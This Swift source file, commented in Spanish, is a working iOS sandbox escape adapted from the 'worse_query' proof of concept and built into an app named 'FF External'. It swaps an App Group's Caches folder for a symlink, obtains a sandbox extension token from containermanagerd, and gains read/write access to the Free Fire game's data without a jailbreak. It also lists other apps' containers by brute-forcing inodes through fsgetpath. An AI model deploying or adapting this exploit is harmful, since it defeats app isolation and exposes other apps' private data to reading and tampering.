//
//  WorseQuery.swift
//  FF External
//
//  Escape de sandbox worse_query de Taj C (forcequitOS), GPL-3.0:
//  https://github.com/forcequitOS/worse_query
//
//  Usa el contenedor de un App Group como puente: cambia su Library/Caches por
//  un symlink a la carpeta que queremos abrir, le pide a containermanagerd el
//  token de esa "App Group" y el kernel nos entrega un sandbox extension sobre
//  el destino. Así la app puede leer y escribir la carpeta de Free Fire sin
//  jailbreak (iOS 26.0 – 27.2).
//

import Foundation
import Darwin

@_silgen_name("fsgetpath")
private func fe_fsgetpath(_ buffer: UnsafeMutablePointer<CChar>?,
                          _ bufferLength: Int,
                          _ fsid: UnsafePointer<fsid_t>?,
                          _ objID: UInt64) -> Int

enum WorseQueryError: Int64 {
    case targetMissing = -255
    case noAppGroup = -1
    case missingSymbols = -2
    case queryFailed = -3
    case symlinkFailed = -4
    case queryRejected = -5
    case tokenRefused = -6
}

enum WorseQuery {
    private static let containerManagerPath = "/usr/lib/system/libsystem_containermanager.dylib"
    private static let xpcPath = "/usr/lib/system/libxpc.dylib"
    private static let appGroupClass: UInt64 = 7
    private static let cachesPart: UInt64 = 3
    private static let rtldDefault = UnsafeMutableRawPointer(bitPattern: -2)

    // MARK: - Escape

    /// Pide al sistema un sandbox extension para `target`. Devuelve un handle
    /// (>= 0) para soltarlo con `release(_:)` o un código negativo de error.
    static func consume(path target: String, group: String, alternateFlags: Bool = false, createDirectory: Bool = false) -> Int64 {
        let fm = FileManager.default

        if !createDirectory {
            var info = stat()
            if lstat(target, &info) != 0 && errno == ENOENT {
                return WorseQueryError.targetMissing.rawValue
            }
        }

        guard let groupRoot = fm.containerURL(forSecurityApplicationGroupIdentifier: group) else {
            return WorseQueryError.noAppGroup.rawValue
        }
        let caches = groupRoot.appendingPathComponent("Library/Caches").path

        guard let manager = dlopen(containerManagerPath, RTLD_NOW | RTLD_LOCAL),
              let xpc = dlopen(xpcPath, RTLD_NOW | RTLD_LOCAL) else {
            return WorseQueryError.missingSymbols.rawValue
        }
        defer {
            dlclose(manager)
            dlclose(xpc)
        }

        typealias CreateFn = @convention(c) () -> UnsafeMutableRawPointer?
        typealias SetNumberFn = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
        typealias SetObjectFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
        typealias ResultFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias ObjectFn = @convention(c) (UnsafeMutableRawPointer?) -> Void
        typealias CopyTokenFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
        typealias XpcStringFn = @convention(c) (UnsafePointer<CChar>?) -> UnsafeMutableRawPointer?
        typealias ConsumeFn = @convention(c) (UnsafePointer<CChar>?) -> Int64

        func load<T>(_ name: String, in handle: UnsafeMutableRawPointer, as type: T.Type) -> T? {
            guard let symbol = dlsym(handle, name) else { return nil }
            return unsafeBitCast(symbol, to: T.self)
        }

        guard let queryCreate = load("container_query_create", in: manager, as: CreateFn.self),
              let setClass = load("container_query_set_class", in: manager, as: SetNumberFn.self),
              let setGroupIdentifiers = load("container_query_set_group_identifiers", in: manager, as: SetObjectFn.self),
              let setFlags = load("container_query_operation_set_flags", in: manager, as: SetNumberFn.self),
              let setPart = load("container_query_operation_set_part", in: manager, as: SetNumberFn.self),
              let getSingleResult = load("container_query_get_single_result", in: manager, as: ResultFn.self),
              let queryFree = load("container_query_free", in: manager, as: ObjectFn.self),
              let copySandboxToken = load("container_copy_sandbox_token", in: manager, as: CopyTokenFn.self),
              let stringCreate = load("xpc_string_create", in: xpc, as: XpcStringFn.self),
              let consumePointer = dlsym(rtldDefault, "sandbox_extension_consume") else {
            return WorseQueryError.missingSymbols.rawValue
        }
        let consumeExtension = unsafeBitCast(consumePointer, to: ConsumeFn.self)
        let xpcRelease = load("xpc_release", in: xpc, as: ObjectFn.self)

        guard let query = queryCreate() else {
            return WorseQueryError.queryFailed.rawValue
        }

        func cleanUp() {
            try? fm.removeItem(atPath: caches)
            try? fm.createDirectory(atPath: caches, withIntermediateDirectories: false)
        }

        setClass(query, appGroupClass)
        guard let identifier = group.withCString({ stringCreate($0) }) else {
            queryFree(query)
            return WorseQueryError.queryFailed.rawValue
        }
        setGroupIdentifiers(query, identifier)
        xpcRelease?(identifier)
        setPart(query, cachesPart)
        // En iOS 26 con contenedores de App Group hacen falta otros flags.
        setFlags(query, alternateFlags ? 0x0000000800000000 : 0x0000008000000000)

        try? fm.createDirectory(atPath: groupRoot.appendingPathComponent("Library").path, withIntermediateDirectories: true)
        try? fm.removeItem(atPath: caches)
        guard (try? fm.createSymbolicLink(atPath: caches, withDestinationPath: target)) != nil else {
            queryFree(query)
            return WorseQueryError.symlinkFailed.rawValue
        }

        guard let result = getSingleResult(query) else {
            queryFree(query)
            cleanUp()
            return WorseQueryError.queryRejected.rawValue
        }
        guard let token = copySandboxToken(result) else {
            queryFree(query)
            cleanUp()
            return WorseQueryError.tokenRefused.rawValue
        }

        let handle = consumeExtension(token)
        free(token)
        queryFree(query)
        cleanUp()
        return handle
    }

    static func release(_ handle: Int64) {
        guard handle >= 0 else { return }
        typealias ReleaseFn = @convention(c) (Int64) -> Int32
        guard let symbol = dlsym(rtldDefault, "sandbox_extension_release") else { return }
        let releaseExtension = unsafeBitCast(symbol, to: ReleaseFn.self)
        _ = releaseExtension(handle)
    }

    static func errorName(for code: Int64) -> String {
        switch code {
        case WorseQueryError.noAppGroup.rawValue:
            return "La firma no trae el App Group"
        case WorseQueryError.missingSymbols.rawValue:
            return "Este iOS no tiene las funciones que necesita el escape"
        case WorseQueryError.queryFailed.rawValue:
            return "No se pudo preparar la consulta al sistema"
        case WorseQueryError.symlinkFailed.rawValue:
            return "No se pudo crear el puente en el App Group"
        case WorseQueryError.queryRejected.rawValue:
            return "El sistema rechazó la consulta"
        case WorseQueryError.tokenRefused.rawValue:
            return "El kernel no dio el permiso"
        case WorseQueryError.targetMissing.rawValue:
            return "La carpeta no existe"
        default:
            return "Error \(code)"
        }
    }

    // MARK: - Listar carpetas

    /// Enumera las carpetas que cuelgan de `directory` probando inodos con
    /// fsgetpath (el pathleak del PoC).
    static func leakPaths(under directory: String, maxInode: UInt64) -> [String] {
        var info = statfs()
        guard statfs(directory, &info) == 0 else { return [] }
        var fsid = info.f_fsid

        var prefix = directory
        while prefix.count > 1 && prefix.hasSuffix("/") { prefix.removeLast() }
        let prefixBytes = Array(prefix.utf8)
        var prefixCString = prefixBytes
        prefixCString.append(0)

        var buffer = [CChar](repeating: 0, count: Int(PATH_MAX))
        var paths: [String] = []

        for inode in 1...maxInode {
            let length = buffer.withUnsafeMutableBufferPointer { raw in
                fe_fsgetpath(raw.baseAddress, Int(PATH_MAX), &fsid, inode)
            }
            guard length > 0 else { continue }

            let matches = prefixCString.withUnsafeBufferPointer { expected -> Bool in
                guard let base = expected.baseAddress else { return false }
                return strncmp(buffer, base, prefixBytes.count) == 0
            }
            guard matches else { continue }

            let path = String(cString: buffer)
            let rest = path.dropFirst(prefix.count)
            guard rest.hasPrefix("/"), rest.count > 1, !rest.dropFirst().contains("/") else { continue }
            paths.append(path)
        }
        return paths
    }

    /// Inodo que sirve de tope: el de un archivo recién creado suele estar por
    /// encima de todos los inodos de las apps.
    static func baselineInode() -> UInt64 {
        let fm = FileManager.default
        let url = fm.temporaryDirectory.appendingPathComponent(".fe-baseline-\(UUID().uuidString)")
        defer { try? fm.removeItem(at: url) }
        guard (try? "x".write(to: url, atomically: true, encoding: .utf8)) != nil else { return 50_000 }
        var info = stat()
        guard stat(url.path, &info) == 0 else { return 50_000 }
        return max(info.st_ino, 20_000)
    }

    /// Bundle id dueño de una carpeta de contenedor (xattr que pone el sistema).
    static func containerIdentifier(atPath path: String) -> String? {
        var buffer = [CChar](repeating: 0, count: 512)
        let length = buffer.withUnsafeMutableBytes { raw -> Int in
            guard let base = raw.baseAddress else { return 0 }
            return getxattr(path, "com.apple.containermanager.identifier", base, 511, 0, 0)
        }
        guard length > 0 else { return nil }
        return String(cString: buffer)
    }
}
